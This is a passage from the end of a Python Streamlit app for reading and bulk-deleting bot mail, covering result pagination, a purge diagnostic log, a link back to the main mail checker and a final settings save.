                f"**[{idx}] [{html.escape(str(bm['folder']))}]** `{html.escape(str(bm['from']))}` — "
                f"**{html.escape(_subj)}** (ID: `{bm['id']}`)"
            )
            if bm["pins"]:
                st.info(f"🔑 PINs detected: {', '.join(bm['pins'])}")

        st.markdown("---")
        bp_c1, bp_c2, bp_c3 = st.columns([1, 2, 1])
        with bp_c1:
            if st.button("Previous Bot Page", disabled=(bot_curr_p <= 1), width="stretch", key="bot_prev_pg"):
                st.session_state.bot_current_page = bot_curr_p - 1
                save_session_cache()
                st.rerun()
        with bp_c2:
            st.markdown(f"<h4 style='text-align: center; margin: 0;'>Page {bot_curr_p} of {bot_total_pages}</h4>", unsafe_allow_html=True)
        with bp_c3:
            if st.button("Next Bot Page", disabled=(bot_curr_p >= bot_total_pages), width="stretch", key="bot_next_pg"):
                st.session_state.bot_current_page = bot_curr_p + 1
                save_session_cache()
                st.rerun()
    else:
        if bot_keyword_terms:
            st.caption("No loaded messages match the entered purge keywords.")
        else:
            st.caption("No messages matching the selected categories are currently loaded in session memory.")

    st.markdown("#### 🛠️ Mass Bot Delete Diagnostic & Diagnose Log Screen")
    if st.session_state.bot_diag_logs:
        st.code(diag_text("bot_diag_logs"), language="text")
    else:
        st.caption("Bot engine traces will be printed here during purge operations.")
# @@END 041 BOT_PURGE


# @@BLOCK 042 BACK_TO_CHECKER deps=041
# --- Back to Checker ---
st.markdown("---")
try:
    st.page_link("app.py", label="← Back to the Mail Checker")
except Exception:
    st.caption("The main checker lives at app.py")

# v13.45: fit() already ran in block 001. Calling it again here assigned the
# widget keys after the widgets existed, which raised inside fit()'s own
# try/except - so it silently did nothing except emit the CSS a second time.
# fit() must be called exactly once per page, and the panel is its own late call.
# @@END 042 BACK_TO_CHECKER


# @@BLOCK 043 TRAILING deps=042
# The last thing a run does is persist the panel and this mail's edits. Forced:
# this is the only call that is guaranteed to be reached after the widgets, so it
# must not be swallowed by the 1 s throttle - there is no later run to retry it.
_reader_ui_save(force=True)
if _UI_WRITE["err"]:
    st.sidebar.warning("Mailbox Reader settings could not be saved. "
                       "Check that the app's user storage is writable.")
# @@END 043 TRAILING
# @@EOF
